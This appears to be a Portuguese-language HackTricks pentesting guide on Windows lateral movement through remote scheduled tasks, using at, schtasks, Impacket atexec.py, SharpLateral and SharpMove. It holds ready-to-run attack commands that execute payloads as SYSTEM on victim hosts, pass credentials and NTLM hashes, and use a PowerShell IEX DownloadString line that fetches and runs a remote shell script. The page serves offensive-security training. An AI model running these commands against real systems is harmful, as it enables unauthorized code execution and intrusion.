# AtExec / SchtasksExec

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="how-it-works"></span>Como funciona

Com acesso administrativo a um host Windows, um operador pode criar e iniciar remotamente uma tarefa agendada. A opção `/S` seleciona o host remoto, `/U` e `/P` fornecem as credenciais para criar a tarefa, quando necessário, e `/RU` seleciona a conta sob a qual a tarefa é executada. O comando indicado por `/TR` precisa existir no sistema remoto.<sup>[[1]](#references)</sup>

O comando antigo `at` também pode agendar um comando em um host remoto quando o serviço Schedule está em execução. Ele executa os trabalhos agendados usando a conta do serviço, que geralmente é `SYSTEM`:<sup>[[5]](#references)</sup>

```cmd
at \\victim 23:00 shutdown -r
```

Crie a tarefa e, em seguida, inicie-a:

```bash
schtasks /create /S <VICTIM> /TN <TASK_NAME> /TR C:\path\executable.exe /SC ONCE /ST 23:00 /RU SYSTEM
schtasks /run /S <VICTIM> /TN <TASK_NAME>
```

Por exemplo:

```bash
schtasks /create /S dcorp-dc.domain.local /SC ONCE /ST 23:00 /RU SYSTEM /TN MyNewTask /TR C:\Windows\Temp\payload.exe
schtasks /run /S dcorp-dc.domain.local /TN MyNewTask
```

Para uma tarefa semanal recorrente, use um agendamento semanal válido e especifique o dia explicitamente:

```cmd
schtasks /create /S dcorp-dc.domain.local /SC WEEKLY /D MON /ST 23:00 /RU SYSTEM /TN MyWeeklyTask /TR C:\Windows\Temp\payload.exe
schtasks /run /S dcorp-dc.domain.local /TN MyWeeklyTask
```

Uma ação de tarefa também pode invocar o PowerShell diretamente. O exemplo de laboratório a seguir baixa e executa um script; hospede a carga útil somente em uma infraestrutura autorizada para a avaliação:

```cmd
schtasks /create /S dcorp-dc.domain.local /SC ONCE /ST 23:00 /RU SYSTEM /TN MyNewTask /TR "powershell.exe -NoProfile -Command \"IEX (New-Object Net.WebClient).DownloadString('http://192.0.2.10/InvokePowerShellTcp.ps1')\""
schtasks /run /S dcorp-dc.domain.local /TN MyNewTask
```

O `atexec.py` do Impacket automatiza a execução remota de comandos por meio do serviço Task Scheduler e aceita autenticação por senha, hash NTLM ou Kerberos.<sup>[[2]](#references)</sup>

```bash
atexec.py 'DOMAIN'/'USER':'PASSWORD'@'target_ip' whoami
```

### <span class="translation-source-anchor" id="impacket-atexec-via-smb"></span>Impacket `atexec` por meio de SMB

Execute comandos pelo Agendador de Tarefas (usando _\pipe\atsvc_ via SMB).\
No **kali** , está localizado em /usr/share/doc/python3-impacket/examples/

```bash
./atexec.py [[domain/]username[:password]@]<targetName or address> "command"
./atexec.py -hashes <LM:NT> administrator@10.10.10.175 "whoami"
```

### <span class="translation-source-anchor" id="sharplateral-and-sharpmove"></span>SharpLateral e SharpMove

O SharpLateral oferece um método de execução por tarefa agendada:<sup>[[3]](#references)</sup>

```bash
SharpLateral schedule HOSTNAME C:\Users\Administrator\Desktop\malware.exe TaskName
```

O SharpMove oferece outra implementação do Task Scheduler:<sup>[[4]](#references)</sup>

```bash
SharpMove.exe action=taskscheduler computername=remote.host.local command="C:\windows\temp\payload.exe" taskname=Debug amsi=true username=domain\\user password=password
```

Mais informações sobre o [**uso de schtasks com silver tickets aqui**](../active-directory-methodology/silver-ticket.md#host).

Remova as tarefas de teste após o uso:

```bash
schtasks /delete /S <VICTIM> /TN <TASK_NAME> /F
```

## <span class="translation-source-anchor" id="references"></span>Referências

- [1] [Microsoft Learn - criação de schtasks](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/schtasks-create)
- [2] [Fortra Impacket - atexec.py](https://github.com/fortra/impacket/blob/master/examples/atexec.py)
- [3] [SharpLateral](https://github.com/mertdas/SharpLateral)
- [4] [SharpMove](https://github.com/0xthirteen/SharpMove)
- [5] [Microsoft Learn - comando `at`](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/at)

{{#include ../../banners/hacktricks-training.md}}
